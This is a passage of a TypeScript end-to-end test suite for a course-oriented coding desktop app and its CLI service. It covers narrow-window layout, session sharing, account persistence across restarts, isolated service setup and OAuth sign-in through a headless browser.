    // Electron's protocol has no window bounds to set, so the page is laid out at the narrow width instead.
    const target = await page.context().newCDPSession(page)

    await target.send("Emulation.setDeviceMetricsOverride", {
      width: 720,
      height: 760,
      deviceScaleFactor: 0,
      mobile: false,
    })
    await page.waitForTimeout(1_000)
    // Below 800 the courses sidebar is not in the window (its Tabs drawer lists tabs only), so the assignments open
    // from the command palette, as a student at that width reaches them.
    await page.keyboard.press("ControlOrMeta+Shift+P")
    await page.getByRole("dialog").getByRole("combobox").fill("Course assignments")
    await page
      .getByRole("option", { name: /^Course assignments/ })
      .first()
      .click({ timeout: 30_000 })
    await listing.getByText("Course assignments").first().waitFor({ timeout: 30_000 })
    await expectStanding(listing, "the assignment dialog in a narrow window")
    await page.keyboard.press("Escape")
    await listing.waitFor({ state: "hidden", timeout: 10_000 })
    await target.send("Emulation.clearDeviceMetricsOverride")
    await page.waitForTimeout(1_000)
    record("E12 in a narrow window the assignments open from the command palette and still fit and wrap")

    await openListing()
    await listing.getByRole("button", { name: "Start", exact: true }).click()
    await page.getByRole("textbox").last().fill("Hello from E12.")
    await page.keyboard.press("Enter")
    await page.getByText("Fixture reply.").first().waitFor({ timeout: 90_000 })
    await page.getByRole("button", { name: "Share", exact: true }).first().click()
    const band = page.getByRole("region", { name: "Share with group" })

    await band.getByRole("button", { name: "Share", exact: true }).click({ timeout: 60_000 })
    const confirm = page.getByRole("dialog").filter({ hasText: /^Share this session with / })

    await confirm.first().waitFor({ timeout: 30_000 })
    await expectStanding(confirm.first(), "the group share confirmation")
    await confirm.getByRole("button", { name: "Share", exact: true }).click()
    await band.getByText("Shared with your group").waitFor({ timeout: 60_000 })
    record("E12 the Share panel's confirmation opens styled before any group chat page, and the session is shared")

    await page
      .getByRole("button", { name: /^New group chat in / })
      .first()
      .click()
    const form = page.getByRole("heading", { name: "New group chat" })

    await form.waitFor({ timeout: 30_000 })
    assert(
      await form.evaluate(
        (element: HTMLElement) => !/^\s*("?times|serif\s*$)/i.test(getComputedStyle(element).fontFamily),
      ),
      "the new group chat form is unstyled",
    )
    record("E12 the sidebar's New group chat opens its form, styled")
  } catch (error) {
    await page.screenshot({ path: path.join(a.root, "failure.png") }).catch(() => undefined)
    const buttons = await page
      .getByRole("button")
      .evaluateAll((elements: Element[]) =>
        elements.map((element) => element.getAttribute("aria-label") || element.textContent?.trim().slice(0, 40)),
      )
      .catch(() => [])

    console.error(`Desktop buttons: ${JSON.stringify(buttons)}`)
    throw error
  }
}

/** E14's account subset needs no model and never starts a student's task. */
async function accountRegression() {
  const a = await student("A")
  const catalog = async () => a.ordinary.experimental.jolli.course.list({ fresh: true })
  const before = await catalog()
  assert(before.account && before.viewer && before.courses.length > 0)
  const assignments = async () =>
    Schema.decodeUnknownSync(Assignments)(await a.task("list", {}))
      .assignments.map((item) => item.id)
      .sort()
  const ids = await assignments()
  assert(ids.length > 0, "E14-A needs a student with assignments")
  await a.restart()
  const after = await catalog()
  assert.equal(after.account, before.account)
  assert.deepEqual(after.courses.map((item) => item.id).sort(), before.courses.map((item) => item.id).sort())
  assert.deepEqual(await assignments(), ids)
  record("E14 the same account, courses and assignments reopen after service restart")
  await a.signed.experimental.credential.logout({ integrationID: "jolli" })
  await a.restart(true)
  const out = await catalog()
  assert(!out.viewer && !out.courses.length)
  record("E14 logout survives service restart and removes course access")
}

/** Only share this run's synthetic session with the explicitly selected demo classmate. */
async function courseRegression() {
  const reader = Number(process.env.JOLLI_E2E_READER_ID)
  assert(Number.isSafeInteger(reader) && reader > 0, "Set JOLLI_E2E_READER_ID to the demo student's numeric id")
  const a = await student("A")
  const catalog = await a.ordinary.experimental.jolli.course.list({ fresh: true })
  const course = catalog.courses.find((item) => item.code === process.env.JOLLI_E2E_COURSE)
  assert(course?.entryState === "open", "Set JOLLI_E2E_COURSE to an open demo course code")
  const assistant = courseAssistant(catalog, course)
  const [providerID, id] = assistant.modelId.split("/")
  const started = await a.ordinary.experimental.jolli.session.start({
    id: `ses_${crypto.randomUUID().replaceAll("-", "").slice(0, 26)}`,
    location: { directory: a.root },
    courseId: course.id,
    assistantId: assistant.id,
    model: { providerID, id },
  })
  assert.equal(started.status, "started")
  const sessionID = started.session.id
  const send = async (text: string) => {
    await a.signed.session.prompt({ sessionID, id: `msg_${crypto.randomUUID()}`, text })
    await a.ordinary.experimental.session.wait({ sessionID }, { signal: AbortSignal.timeout(60_000) })
    assert.equal(outcomeOf(a.root, sessionID), "succeeded")
  }
  await send("E14: Give a short example of a list.")
  record("E14 starts an ordinary session with the course assistant and its model and receives a reply")
  await a.restart()
  await send("E14: Give a second example.")
  const history = (await a.ordinary.message.list({ sessionID, order: "asc", limit: 100 })).data
  assert.equal(history.filter((item) => item.type === "user").length, 2)
  assert(
    history.filter((item) => item.type === "assistant" && item.content.some((part) => part.type === "text")).length >=
      2,
  )
  record("E14 both exchanges are readable after continuing the same course session across restart")
  const share = a.ordinary.experimental.jolli.share
  const before = await share.get({ sessionID })
  assert(before.members.some((member) => member.kind === "student" && member.userId === reader))
  const granted = async () => {
    const current = await share.readers({ sessionID })
    assert.equal(current.status, "ok")
    return current.readers.some((item) => item.kind === "person" && item.userId === reader)
  }
  assert.equal(await granted(), false)
  await withCleanup(
    async () => {
      assert.equal((await share.add({ sessionID, subject: reader })).status, "ok")
      assert(await granted())
    },
    async () => {
      assert.equal((await share.remove({ sessionID, subject: String(reader) })).status, "ok")
      assert.equal(await granted(), false)
    },
  )
  record("E14 the original reader grant appears and disappears on independent reads")
}

async function desktopRegression() {
  const a = await desktopStudent("A")
  const catalog = await a.ordinary.experimental.jolli.course.list({ fresh: true })
  assert(catalog.account && catalog.courses.length > 0)
  const ids = catalog.courses.map((course) => course.id).sort()
  record("E14 the Desktop service loads the signed-in student's courses")
  await a.restart()
  const reopened = await a.ordinary.experimental.jolli.course.list({ fresh: true })
  assert.equal(reopened.account, catalog.account)
  assert.deepEqual(reopened.courses.map((course) => course.id).sort(), ids)
  record("E14 Desktop restores the same account and courses after the application and service restart")
}

/**
 * A student on Jolli Code Desktop, run from a Linux package or this checkout in an isolated root: its own profile,
 * database and background service, the developer's own app and service untouched. The service is signed in through
 * its CLI, and the window is driven over the DevTools protocol. Stopped, with every process it started, however the
 * case ends.
 */
async function desktopStudent(name: "A" | "B") {
  const packaged = process.env.JOLLI_E2E_DESKTOP
  const serviceOnly = packaged && selected === "E14-D"
  const email = process.env[`JOLLI_E2E_${name}_EMAIL`]
  const password = process.env[`JOLLI_E2E_${name}_PASSWORD`]

  assert(email && password, `JOLLI_E2E_${name}_EMAIL and JOLLI_E2E_${name}_PASSWORD are required`)
  const root = await realpath(await mkdtemp(path.join(os.tmpdir(), `jolli-v2-e2e-desktop-${name}-`)))
  const port = 9300 + Math.floor(Math.random() * 600)
  const local = "localhost,127.0.0.1,0.0.0.0,::1,jolli-local.me,.jolli-local.me"
  const version = (await new Response(Bun.spawn([binary, "--version"]).stdout).text()).trim().split(/\s+/).pop()

  await mkdir(path.join(root, "home"))
  const environment = {
    // The developer's own settings stay out, and so does a proxy: the desktop reaches its service on 0.0.0.0.
    ...Object.fromEntries(
      Object.entries(process.env).filter(
        ([key]) =>
          !/^(JOLLICODE_|OPENCODE_|OTEL_|SENTRY_)/.test(key) && !/^(http_proxy|https_proxy|all_proxy)$/i.test(key),
      ),
    ),
    JOLLICODE_CONFIG_DIR: path.join(root, "config"),
    JOLLICODE_DB: path.join(root, "data", "jollicode.db"),
    OPENCODE_TEST_HOME: path.join(root, "home"),
    ...(packaged ? { HOME: path.join(root, "home") } : {}),
    OPENCODE_TEST_ONBOARDING: "0",
    OPENCODE_DESKTOP_TEST_ROOT: root,
    OPENCODE_DESKTOP_REMOTE_DEBUGGING_PORT: String(port),
    OPENCODE_DESKTOP_DISABLE_PROTOCOL_REGISTRATION: "1",
    JOLLI_URL: origin,
    JOLLICODE_FLAGS: "jolli_login,jolli_session,jolli_group_chat," + codeMode,
    // The source service reports the compiled CLI's version, so the CLI signs it in without a version mismatch.
    JOLLICODE_CLI_VERSION: version?.replace(/^v/, ""),
    NO_PROXY: local,
    no_proxy: local,
  }
  // Every process started for this root that still shows its environment, the background service that outlives the
  // window included.
  const owned = async () =>
    (
      await Promise.all(
        (await readdir("/proc"))
          .filter((pid) => /^\d+$/.test(pid))
          .map(async (pid) =>
            (await readFile(`/proc/${pid}/environ`, "utf8").catch(() => "")).includes(
              `OPENCODE_DESKTOP_TEST_ROOT=${root}`,
            )
              ? Number(pid)
              : undefined,
          ),
      )
    ).filter((pid) => pid !== undefined)
  // Each launch's process group: Electron rewrites its process title over its environment, so only its group, which
  // it shares with the `bun dev:desktop` that started it, still names it.
  const groups: number[] = []
  const kill = async () => {
    for (const signal of ["SIGTERM", "SIGKILL"] as const) {
      for (const pid of [...groups.map((group) => -group), ...(await owned())]) {
        try {
          process.kill(pid, signal)
        } catch {}
      }
      await Bun.sleep(3_000)
    }
  }
  const { chromium } = await import(
    createRequire(path.join(import.meta.dir, "../../app/package.json")).resolve("@playwright/test")
  )
  /** Starts the desktop over the root and returns its window, signed in or not as the root's service is. */
  const launch = async () => {
    const dev = Bun.spawn(packaged ? [packaged] : ["bun", "dev:desktop"], {
      cwd: path.resolve(import.meta.dir, "../../.."),
      env: environment,
      stdout: Bun.file(path.join(root, "dev.log")),
      stderr: Bun.file(path.join(root, "dev.err")),
      detached: true,
    })

    groups.push(dev.pid)
    // Packaged Dev disables CDP. E14-D exercises service registration and restart, not renderer controls.
    if (serviceOnly) return
    await until(
      () => {
        assert.equal(dev.exitCode, null, "Desktop exited before opening its debugging port")
        return fetch(`http://127.0.0.1:${port}/json/version`)
          .then((response) => response.ok)
          .catch(() => false)
      },
      `${name}'s desktop window`,
      300_000,
    )
    // `noDefaults` keeps Playwright from emulating a color scheme on the window.
    const browser = await chromium.connectOverCDP(`http://127.0.0.1:${port}`, { noDefaults: true })

    // Playwright is loaded untyped from the app package, so its pages are walked rather than mapped.
    return until(() => {
      for (const context of browser.contexts())
        for (const item of context.pages()) if (!item.url().startsWith("devtools:")) return item

      return undefined
    }, `${name}'s desktop page`)
  }

  stops.push(async () => {
    await kill()
    if (keep) return console.log(`${name} (Desktop): kept ${root}`)
    await rm(root, { recursive: true, force: true })
  })
  const window = { page: await launch() }

  // The dev window loads routes from Vite on demand; under load one can fail to arrive and the window shows its error
  // page. Reloading fetches it again.
  const shown = async (target: { waitFor(options: { timeout: number }): Promise<void> }, ms: number) => {
    const failed = window.page.getByText("Something went wrong").first()

    for (let attempt = 0; ; attempt++) {
      const seen = await Promise.race([
        target.waitFor({ timeout: ms }).then(() => "target" as const),
        failed.waitFor({ timeout: ms }).then(() => "failed" as const),
      ]).catch(() => "neither" as const)

      if (seen === "target") return
      assert(seen === "failed", `${name}'s desktop window showed neither what was awaited nor its error page`)
      assert(attempt < 3, `${name}'s desktop window kept failing to load`)
      await window.page.reload()
    }
  }

  if (!serviceOnly) await shown(window.page.getByText("Sign in with Jolli").first(), 180_000)
  // Packaged Desktop elects its own service. Only the development launcher forces port 3084.
  const endpoint = async () => {
    if (packaged) {
      const file = path.join(root, "state", Brand.bin, "service.json")
      const service = await until(() => Service.discover({ file }), "packaged service registration")
      assert(service?.auth, "Missing packaged service registration")
      return { url: service.url, service: service.auth.password }
    }
    const config = Schema.decodeUnknownSync(Schema.fromJsonString(Schema.Struct({ password: Schema.String })))(
      await readFile(path.join(root, "config", "service-local.json"), "utf8"),
    )
    return { url: "http://127.0.0.1:3084", service: config.password }
  }
  const connection = { current: await endpoint() }

  await signIn(
    { name, root, ...connection.current },
    {
      ...environment,
      JOLLICODE_CONFIG_DIR: path.join(root, "cli-config"),
      JOLLICODE_DB: path.join(root, "cli.db"),
      XDG_CONFIG_HOME: path.join(root, "cli-config"),
      XDG_DATA_HOME: path.join(root, "cli-data"),
      XDG_STATE_HOME: path.join(root, "cli-state"),
    },
    email,
    password,
  )
  if (!serviceOnly) await shown(window.page.getByRole("button", { name: "Courses", exact: true }), 120_000)

  return {
    root,
    get page() {
      return window.page
    },
    /** Quits the desktop and every process of its root, then starts it again over the same profile and service data. */
    restart: async () => {
      await kill()
      window.page = await launch()
      if (!serviceOnly) await shown(window.page.getByRole("button", { name: "Courses", exact: true }), 180_000)
      connection.current = await endpoint()
    },
    /** The desktop's service, as its window reaches it: for checks the window cannot show. */
    get ordinary() {
      return OpenCode.make({
        baseUrl: connection.current.url,
        headers: { authorization: `Basic ${btoa(`${Brand.authUsername}:${connection.current.service}`)}` },
      })
    },
    /** The id of the session holding `text`, from the desktop's database. */
    sessionWith: (text: string) => {
      using database = new Database(path.join(root, "data", "jollicode.db"), { readonly: true })
      const row = database
        .query("SELECT session_id FROM session_message WHERE data LIKE ? LIMIT 1")
        .get(`%${text}%`) as { session_id: string } | null

      return row?.session_id
    },
  }
}

/** How the session's last step ended, from its latest idle record; undefined before any. */
function outcomeOf(root: string, sessionID: string) {
  using database = new Database(path.join(root, "jollicode.db"), { readonly: true })
  const row = database
    .query("SELECT data FROM session_message WHERE session_id = ? AND type = 'idle' ORDER BY seq DESC LIMIT 1")
    .get(sessionID) as { data: string } | null

  return row
    ? Schema.decodeUnknownSync(Schema.Struct({ outcome: Schema.String }))(JSON.parse(row.data)).outcome
    : undefined
}

/** Every stored tool part of the session, as its raw JSON. */
function toolOutputs(root: string, sessionID: string) {
  using database = new Database(path.join(root, "jollicode.db"), { readonly: true })

  return (
    database.query("SELECT data FROM session_part WHERE session_id = ? AND type = 'tool'").all(sessionID) as {
      data: string
    }[]
  ).map((row) => row.data)
}

/** The instant a backend log line was written, in its own UTC clock, or 0 for a line without one. */
function logTime(line: string) {
  const stamp = line.match(/^\[(\d{4}-\d{2}-\d{2} \d{2}:\d{2}:\d{2})\]/)?.[1]

  return stamp ? Date.parse(`${stamp.replace(" ", "T")}Z`) : 0
}

function cardOf(payload: unknown) {
  return Schema.decodeUnknownOption(
    Schema.Struct({
      sharedSession: Schema.Struct({
        publicSessionId: Schema.optionalKey(Schema.NullOr(Schema.String)),
        state: Schema.optionalKey(Schema.String),
        frozenAt: Schema.optionalKey(Schema.String),
      }),
    }),
  )(payload).pipe((value) => (value._tag === "Some" ? value.value.sharedSession : undefined))
}

/**
 * One student: an isolated home and compiled standalone service at the backend, signed in through its web pages.
 * `ordinary` is the HTTP client; `task` calls the course-task RPC with the service's interactive proof, as the
 * desktop's private channel does.
 */
async function student(name: "A" | "B", flags: readonly string[] = [], search?: URL) {
  const email = process.env[`JOLLI_E2E_${name}_EMAIL`]
  const password = process.env[`JOLLI_E2E_${name}_PASSWORD`]

  assert(email && password, `JOLLI_E2E_${name}_EMAIL and JOLLI_E2E_${name}_PASSWORD are required`)
  const curl = selected === "E05-A" && (!staging || process.env.JOLLI_E2E_PROBE === "shell")
  const shell = curl ? await curlProbeEnv() : selected === "E15-A" ? shellProbeEnv : {}
  const root = await realpath(await mkdtemp(path.join(os.tmpdir(), `jolli-v2-e2e-${name}-`)))
  const environment = {
    ...Object.fromEntries(
      Object.entries(isolatedEnv(root)).filter(([key]) => !BrandEnv.isSensitive(key) && !key.startsWith("JOLLI_E2E_")),
    ),
    JOLLI_URL: origin,
    ...shell,
    JOLLICODE_FLAGS: [
      "jolli_login",
      "jolli_session",
      "jolli_group_chat",
      ...flags,
      codeMode,
      "-home_memory",
      "-sqlite_fts",
    ].join(","),
    JOLLICODE_CONFIG_CONTENT:
      staging && process.env.JOLLI_E2E_PROBE === "provider" ? JSON.stringify({ websearch: { provider } }) : "{}",
    JOLLICODE_DISABLE_MODELS_FETCH: "true",
  }
  // The running service; a restart replaces it over the same home, database and credential.
  if (search) await installSearch(path.join(root, "config"), search)
  const service = { value: await serve(name, root, environment) }

  stops.push(async () => {
    await service.value.stop()
    if (keep) return console.log(`${name}: kept ${root}`)
    await rm(root, { recursive: true, force: true })
  })

  const current = {
    name,
    root,
    get ordinary() {
      return service.value.ordinary
    },
    /** The student's environment: the same home a terminal client reads. */
    environment,
    /** The service's address and password, as a terminal client signs in to it with them. */
    get url() {
      return service.value.url
    },
    get secret() {
      return service.value.secret
    },
    /** The client whose prompts and replies carry the service's interactive proof, as a student's typing does. */
    get signed() {
      return service.value.signed
    },
    /** Stops the service and starts it again over the same home: the student stays signed in. */
    restart: async (signedOut = false) => {
      await current.stop()
      await current.start(signedOut)
    },
    /** Signs this home's service in to another account, through the backend's web pages. */
    signInAs: async (otherEmail: string, otherPassword: string) => {
      await signIn(
        { name, root, url: service.value.url, service: service.value.secret },
        environment,
        otherEmail,
        otherPassword,
      )
      await catalogReady(name, root, service.value.ordinary)
    },
    /** Stops the service, as a student quitting does; `start` brings it back over the same home. */
    stop: () => service.value.stop(),
    start: async (signedOut = false) => {
      service.value = await serve(name, root, environment)
      if (!signedOut) await catalogReady(name, root, service.value.ordinary)
    },
    task: async (method: string, input: { [key: string]: JsonValue }) =>
      (
        await service.value.signed.rpc.call({
          rpcID: "jolli.course-task",
          method,
          location: { directory: root },
          input,
        })
      ).output,
    /** Starts the task's session, as the assignment dialog does, and returns its id. */
    startTask: async (target: Target) => {
      assert(target.start, "The task is not startable")

      if (target.start.sessionID) return target.start.sessionID

      const sessionID = `ses_${crypto.randomUUID().replaceAll("-", "").slice(0, 26)}`
      const started = await current.task("start", {
        assignmentId: target.task.assignmentId,
        partId: target.task.partId,
        sessionID,
        courseId: target.task.courseId,
        assistantId: target.start.assistantId,
        model: target.start.model,
        groupID: target.groupID,
      })

      assert(started && typeof started === "object" && "sessionID" in started, JSON.stringify(started))

      return sessionID
    },
  }

  await signIn({ name, root, url: service.value.url, service: service.value.secret }, environment, email, password)
  await catalogReady(name, root, service.value.ordinary)
  if (search) await waitForSearch(service.value.ordinary, root)

  return current
}

/** Tasks offer only a model the catalog grants, so nothing is read before the model directory has answered. */
async function catalogReady(name: string, root: string, ordinary: ReturnType<typeof OpenCode.make>) {
  const catalog = await until(async () => {
    const status = await ordinary.integration
      .get({ integrationID: "jolli", location: { directory: root } })
      .then((value) => value.data.experimental?.modelCatalog?.status)
      .catch(() => undefined)

    return status === "ready" || status === "empty" || status === "failed" ? status : undefined
  }, `${name}'s model catalog`)

  // An empty directory is an answer: the gateway offers no model now, so no task is startable.
  assert.notEqual(catalog, "failed", `${name}'s Jolli model catalog failed to load`)
}

/** One compiled standalone service over the student's home, with its ordinary and interactive clients. */
async function serve(name: string, root: string, environment: Record<string, string | undefined>) {
  const secret = crypto.randomUUID()
  const child = Bun.spawn([binary, "serve", "--stdio", "--port", "0"], {
    cwd: root,
    env: { ...environment, JOLLICODE_PASSWORD: secret, OPENCODE_STANDALONE_INTERACTIVE: "1" },
    stdin: "pipe",
    stdout: "pipe",
    stderr: "pipe",
  })
  const stderr = new Response(child.stderr).text()
  const stop = async () => {
    // A case may stop the service itself; the cleanup then finds it gone.
    if (child.exitCode !== null) return
    child.stdin.end()
    await child.exited
    if (child.exitCode !== 0) console.error(sanitize(await stderr))
  }
  const reader = child.stdout.pipeThrough(new TextDecoderStream()).getReader()
  const line = await (async function first(text: string): Promise<string> {
    if (text.includes("\n")) return text

    const chunk = await reader.read()

    if (chunk.done) throw new Error(`${name}'s service exited before readiness: ${sanitize(await stderr)}`)

    return first(text + chunk.value)
  })("")

  reader.releaseLock()
  const ready = Schema.decodeUnknownSync(
    Schema.fromJsonString(Schema.Struct({ url: Schema.String, interactiveKey: Schema.String })),
  )(line.split("\n")[0])
  const key = Redacted.make(ready.interactiveKey)
  const options = { baseUrl: ready.url, headers: { authorization: `Basic ${btoa(`${Brand.authUsername}:${secret}`)}` } }
  const signed = OpenCode.make({
    ...options,
    fetch: Object.assign(
      (input: Parameters<typeof fetch>[0], init?: Parameters<typeof fetch>[1]) => {
        const url = new URL(String(input))
        const headers = new Headers(init?.headers)

        headers.set(
          InteractivePrompt.header,
          InteractivePrompt.sign(key, url.pathname + url.search, String(init?.body)),
        )

        return fetch(input, { ...init, headers, redirect: "error" })
      },
      { preconnect: fetch.preconnect },
    ),
  })

  const ordinary = OpenCode.make(options)
  try {
    const flags = await ordinary.experimental.flag.get({ location: { directory: root } })
    assert.equal(flags.data.full_codemode, full, "Unexpected compiled full_codemode flag")
    return { url: ready.url, secret, ordinary, signed, stop }
  } catch (error) {
    await stop()
    throw error
  }
}

/** Runs the CLI's OAuth login against the service and completes it in a headless browser on the backend's pages. */
async function signIn(
  current: { readonly name: string; readonly root: string; readonly url: string; readonly service: string },
  environment: Record<string, string | undefined>,
  email: string,
  password: string,
) {
  const login = Bun.spawn([binary, "auth", "login", "jolli", "--method", "oauth", "--server", current.url], {
    cwd: current.root,
    env: { ...environment, JOLLICODE_PASSWORD: current.service },
    stdin: "ignore",
    stdout: "pipe",
    stderr: "pipe",
  })
  const stderr = new Response(login.stderr).text()
  const output = { text: "" }
  const collected = (async () => {
    for await (const chunk of login.stdout.pipeThrough(new TextDecoderStream())) output.text += chunk
  })()
  const address = await until(async () => {
    if (login.exitCode !== null) {
      await collected
      throw new Error(
        `${current.name}'s login exited before authorization (${login.exitCode}): ${sanitize(await stderr)}`,
      )
    }
    return output.text.replace(/\x1b\[[0-9;]*m/g, "").match(/https:\/\/\S+\/login\?[^\s│]+/)?.[0]
  }, `${current.name}'s authorization address`)
  if (new URL(address).origin !== new URL(origin).origin) {
    login.kill()
    await login.exited
    throw new Error(`Login origin ${new URL(address).origin} does not match the configured test backend`)
  }
  // Playwright is the app package's; loading it from there keeps the CLI's dependencies unchanged.
  const { chromium } = await import(
    createRequire(path.join(import.meta.dir, "../../app/package.json")).resolve("@playwright/test")
  )
  const browser = await chromium.launch()

  try {
    const page = await browser.newPage()

    await page.goto(address)
    // The backend's pages can come up blank while a desktop starting alongside builds its web UI: a reload asks again.
    // A sign-in page that never shows its form says where it went instead.
    for (let attempt = 0; ; attempt++) {
      const missing = await page
        .locator("input[type=email]")
        .waitFor({ timeout: 90_000 })
        .then(
          () => undefined,
          (cause: unknown) => cause,
        )

      if (missing === undefined) break
      if (attempt === 2) {
        const text = await page
          .locator("body")
          .innerText()
          .catch(() => "")

        throw new Error(
          `${current.name}'s sign-in page showed no form at ${page.url()}: ${sanitize(text.slice(0, 300))}`,
          { cause: missing },
        )
      }
      await page.reload()
    }
    assert.equal(new URL(page.url()).origin, new URL(origin).origin, "Unexpected test login form origin")
    await page.locator("input[type=email]").fill(email)
    await page.locator("input[type=password]").fill(password)
    await page.getByRole("button", { name: "Sign In", exact: true }).click()
    // A consent page asks before the code goes to the CLI; an account already consented goes straight on.
    const authorize = page.getByRole("button", { name: /^(Authorize|Allow|Continue)$/ })

    await until(
      async () => {
        if (new URL(page.url()).hostname === "127.0.0.1") return true

        if (
          await page
            .getByText("Invalid email or password.")
            .isVisible()
            .catch(() => false)
        )
          throw new Error(`${current.name}'s sign-in was refused: invalid email or password`)

        if (await authorize.isVisible().catch(() => false)) await authorize.click().catch(() => undefined)

        return login.exitCode !== null
        // A desktop starting alongside builds its web UI, which can slow the sign-in pages well past a minute.
      },
      `${current.name}'s sign-in`,
      180_000,
    ).catch(async (cause: unknown) => {
      const text = await page
        .locator("body")
        .innerText()
        .catch(() => "")

      throw new Error(`${current.name}'s sign-in stopped at ${page.url()}: ${sanitize(text.slice(0, 300))}`, { cause })
    })
  } finally {
    await browser.close()
  }

  assert.equal(await login.exited, 0, `${current.name}'s login failed: ${sanitize(await stderr)}`)
  await collected
  record(`${current.name} signs in through the backend's web pages and the compiled CLI's loopback callback`)
}

async function until<A>(read: () => A | Promise<A>, label: string, ms = 60_000): Promise<NonNullable<A>> {
  const deadline = Date.now() + ms

  while (Date.now() < deadline) {
    const value = await read()

    if (value) return value
    await Bun.sleep(250)
  }

  throw new Error(`Timed out waiting for ${label}`)
}

function sanitize(text: string) {
  return secrets.reduce((value, secret) => value.replaceAll(secret, "[redacted]"), text)
}

function record(message: string) {
  console.log(`PASS ${message}`)
}

function skip(message: string) {
  console.log(`SKIP ${message}`)
}
